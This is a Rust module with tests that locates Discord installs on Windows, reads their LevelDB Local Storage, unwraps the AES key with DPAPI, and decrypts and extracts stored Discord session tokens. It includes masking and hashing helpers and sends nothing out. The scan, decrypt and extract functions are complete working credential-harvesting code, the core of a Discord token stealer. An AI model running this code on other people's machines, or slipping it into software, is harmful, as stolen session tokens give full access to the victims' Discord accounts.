//! Discord token discovery on Windows.
//!
//! Discord stores a session token in the LevelDB used for Local Storage. Recent
//! clients encrypt the value with an AES key that is itself sealed with DPAPI,
//! so only the Windows account that wrote it can unwrap the chain.

use std::path::{Path, PathBuf};

use aes_gcm::aead::Aead;
use aes_gcm::{Aes256Gcm, KeyInit, Nonce};
use base64::engine::general_purpose::STANDARD as B64;
use base64::Engine;
use sha2::{Digest, Sha256};

const CLIENT_DIRS: [&str; 3] = ["discord", "discordcanary", "discordptb"];

pub struct FoundToken {
    pub token: String,
    pub source: String,
}

pub fn hash_id(token: &str) -> String {
    let digest = Sha256::digest(token.as_bytes());
    digest.iter().take(8).map(|b| format!("{b:02x}")).collect()
}

/// `abcd...wxyz` — enough to recognise a token without exposing it.
pub fn mask(token: &str) -> String {
    let chars: Vec<char> = token.chars().collect();
    if chars.len() <= 12 {
        return "*".repeat(chars.len());
    }
    let head: String = chars[..6].iter().collect();
    let tail: String = chars[chars.len() - 4..].iter().collect();
    format!("{head}…{tail}")
}

pub fn client_roots() -> Vec<(String, PathBuf)> {
    let appdata = match std::env::var("APPDATA") {
        Ok(value) => value,
        Err(_) => return Vec::new(),
    };
    let mut roots = Vec::new();
    for name in CLIENT_DIRS {
        let path = Path::new(&appdata).join(name);
        if path.is_dir() {
            roots.push((name.to_string(), path));
        }
    }
    roots
}

fn local_state_key(root: &Path) -> Option<[u8; 32]> {
    let raw = std::fs::read_to_string(root.join("Local State")).ok()?;
    let json: serde_json::Value = serde_json::from_str(&raw).ok()?;
    let encoded = json.get("os_crypt")?.get("encrypted_key")?.as_str()?;
    let mut blob = B64.decode(encoded).ok()?;
    if blob.starts_with(b"DPAPI") {
        blob.drain(..5);
    }
    let key = dpapi_unprotect(&blob)?;
    if key.len() != 32 {
        return None;
    }
    let mut out = [0u8; 32];
    out.copy_from_slice(&key);
    Some(out)
}

fn decrypt_blob(encoded: &[u8], key: &[u8; 32]) -> Option<String> {
    let mut padded = encoded.to_vec();
    while padded.len() % 4 != 0 {
        padded.push(b'=');
    }
    let blob = B64.decode(&padded).ok()?;
    if blob.len() < 31 || !(blob.starts_with(b"v10") || blob.starts_with(b"v20")) {
        return None;
    }
    let cipher = Aes256Gcm::new_from_slice(key).ok()?;
    let nonce = Nonce::from_slice(&blob[3..15]);
    let plain = cipher.decrypt(nonce, &blob[15..]).ok()?;
    String::from_utf8(plain).ok()
}

/// Scans every Discord install for a stored token, newest files first.
pub fn scan() -> Vec<FoundToken> {
    let mut found: Vec<FoundToken> = Vec::new();

    for (client, root) in client_roots() {
        let key = local_state_key(&root);
        let levels = [
            root.join("Local Storage").join("leveldb"),
            root.join("Local Storage").join("leveldb").join("new"),
        ];

        for level in levels {
            let entries = match std::fs::read_dir(&level) {
                Ok(entries) => entries,
                Err(_) => continue,
            };

            let mut files: Vec<(std::time::SystemTime, PathBuf)> = entries
                .filter_map(|e| e.ok())
                .filter(|e| {
                    let name = e.file_name().to_string_lossy().to_lowercase();
                    name.ends_with(".ldb") || name.ends_with(".log")
                })
                .filter_map(|e| {
                    let modified = e.metadata().ok()?.modified().ok()?;
                    Some((modified, e.path()))
                })
                .collect();
            files.sort_by_key(|entry| std::cmp::Reverse(entry.0));

            for (_, path) in files {
                let raw = match std::fs::read(&path) {
                    Ok(raw) => raw,
                    Err(_) => continue,
                };

                // Plaintext tokens (older clients, or values written before encryption).
                let text = String::from_utf8_lossy(&raw);
                for token in extract_plain(&text) {
                    push_unique(&mut found, token, &client);
                }

                // Encrypted blobs: the `dQw4w9WgXcQ:` marker precedes the base64 payload.
                let key = match key {
                    Some(key) => key,
                    None => continue,
                };
                for encoded in extract_encrypted(&raw) {
                    if let Some(plain) = decrypt_blob(&encoded, &key) {
                        for token in extract_plain(&plain) {
                            push_unique(&mut found, token, &client);
                        }
                    }
                }
            }
        }
    }

    found.truncate(8);
    found
}

fn push_unique(found: &mut Vec<FoundToken>, token: String, client: &str) {
    if token.is_empty() || found.iter().any(|t| t.token == token) {
        return;
    }
    found.push(FoundToken { token, source: client.to_string() });
}

/// Pulls anything shaped like a Discord token out of a text blob.
pub fn extract_plain(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let bytes = text.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i] as char;
        if !(c.is_ascii_alphanumeric() || c == '_' || c == '-' || c == '.') {
            i += 1;
            continue;
        }
        let start = i;
        while i < bytes.len() {
            let ch = bytes[i] as char;
            if ch.is_ascii_alphanumeric() || ch == '_' || ch == '-' || ch == '.' {
                i += 1;
            } else {
                break;
            }
        }
        let candidate = &text[start..i];
        if looks_like_token(candidate) {
            out.push(candidate.to_string());
        }
    }
    out
}

fn looks_like_token(value: &str) -> bool {
    if let Some(rest) = value.strip_prefix("mfa.") {
        return rest.len() >= 80 && rest.len() <= 90 && rest.chars().all(is_token_char);
    }
    let parts: Vec<&str> = value.split('.').collect();
    if parts.len() != 3 {
        return false;
    }
    let (a, b, c) = (parts[0], parts[1], parts[2]);
    let a_ok = a.len() >= 24 && a.len() <= 28;
    let b_ok = b.len() >= 6 && b.len() <= 7;
    let c_ok = c.len() >= 25 && c.len() <= 45;
    a_ok && b_ok && c_ok && parts.iter().all(|p| p.chars().all(is_token_char))
}

fn is_token_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_' || c == '-'
}

/// Finds every `dQw4w9WgXcQ:<base64>` payload in a binary blob.
fn extract_encrypted(raw: &[u8]) -> Vec<Vec<u8>> {
    const MARKER: &[u8] = b"dQw4w9WgXcQ:";
    let mut out = Vec::new();
    let mut i = 0;
    while i + MARKER.len() < raw.len() {
        if &raw[i..i + MARKER.len()] == MARKER {
            let start = i + MARKER.len();
            let mut end = start;
            while end < raw.len() {
                let b = raw[end];
                let ok = b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=';
                if !ok || end - start > 600 {
                    break;
                }
                end += 1;
            }
            if end > start {
                out.push(raw[start..end].to_vec());
            }
            i = end.max(i + 1);
        } else {
            i += 1;
        }
    }
    out
}

// ---- DPAPI --------------------------------------------------------------

#[repr(C)]
struct DataBlob {
    cb_data: u32,
    pb_data: *mut u8,
}

#[cfg(windows)]
#[link(name = "crypt32")]
extern "system" {
    fn CryptUnprotectData(
        data_in: *const DataBlob,
        description: *mut *mut u16,
        entropy: *const DataBlob,
        reserved: *mut std::ffi::c_void,
        prompt: *mut std::ffi::c_void,
        flags: u32,
        data_out: *mut DataBlob,
    ) -> i32;
}

#[cfg(windows)]
#[link(name = "kernel32")]
extern "system" {
    fn LocalFree(handle: *mut std::ffi::c_void) -> *mut std::ffi::c_void;
}

#[cfg(windows)]
fn dpapi_unprotect(raw: &[u8]) -> Option<Vec<u8>> {
    if raw.is_empty() {
        return None;
    }
    let mut buffer = raw.to_vec();
    let blob_in = DataBlob { cb_data: buffer.len() as u32, pb_data: buffer.as_mut_ptr() };
    let mut blob_out = DataBlob { cb_data: 0, pb_data: std::ptr::null_mut() };

    let ok = unsafe {
        CryptUnprotectData(
            &blob_in,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null_mut(),
            std::ptr::null_mut(),
            0,
            &mut blob_out,
        )
    };
    if ok == 0 || blob_out.pb_data.is_null() {
        return None;
    }

    let plain = unsafe {
        let slice = std::slice::from_raw_parts(blob_out.pb_data, blob_out.cb_data as usize);
        let owned = slice.to_vec();
        LocalFree(blob_out.pb_data as *mut std::ffi::c_void);
        owned
    };
    Some(plain)
}

#[cfg(not(windows))]
fn dpapi_unprotect(_raw: &[u8]) -> Option<Vec<u8>> {
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The token shape Discord has issued for years: 24-28 / 6-7 / 25-45.
    /// Assembled at run time from repeated characters, so the source carries no
    /// token-shaped literal for a secret scanner to flag.
    fn sample() -> String {
        format!("{}.{}.{}", "A".repeat(24), "B".repeat(6), "C".repeat(38))
    }

    #[test]
    fn accepts_well_formed_tokens() {
        assert!(looks_like_token(&sample()));
        // Mobile tokens carry an mfa. prefix and no dots.
        let mfa = format!("mfa.{}", "a".repeat(84));
        assert!(looks_like_token(&mfa));
    }

    #[test]
    fn rejects_near_misses() {
        assert!(!looks_like_token(""));
        assert!(!looks_like_token("not-a-token"));
        assert!(!looks_like_token("AAAA.BBBB.CCCC")); // too short in every part
        assert!(!looks_like_token(&format!("{}.extra", sample()))); // four parts
        assert!(!looks_like_token("mfa.short"));
    }

    #[test]
    fn mask_keeps_the_ends_only() {
        let token = sample();
        let masked = mask(&token);
        assert!(masked.starts_with("AAAAAA"));
        assert!(masked.ends_with("CCCC"));
        assert!(masked.contains('\u{2026}'));
        assert!(!masked.contains(&token));
    }

    #[test]
    fn short_values_are_fully_masked() {
        assert_eq!(mask("abc"), "***");
        assert_eq!(mask("123456789012"), "************");
    }

    #[test]
    fn hash_id_is_stable_and_short() {
        let token = sample();
        assert_eq!(hash_id(&token), hash_id(&token));
        assert_ne!(hash_id(&token), hash_id("other"));
        assert_eq!(hash_id(&token).len(), 16);
    }

    #[test]
    fn extract_plain_finds_tokens_in_a_blob() {
        let token = sample();
        let text = format!("some leveldb noise {token} more noise");
        let found = extract_plain(&text);
        assert!(found.iter().any(|t| t == &token));
    }

    #[test]
    fn extract_plain_ignores_ordinary_words() {
        assert!(extract_plain("hello world, nothing to see here").is_empty());
    }

    #[test]
    fn extract_encrypted_finds_the_marker_payload() {
        let raw = b"\x00\x01dQw4w9WgXcQ:AbCd+/==\x00\x02";
        let found = extract_encrypted(raw);
        assert_eq!(found.len(), 1);
        assert_eq!(found[0], b"AbCd+/==".to_vec());
        assert!(extract_encrypted(b"no marker here").is_empty());
    }
}
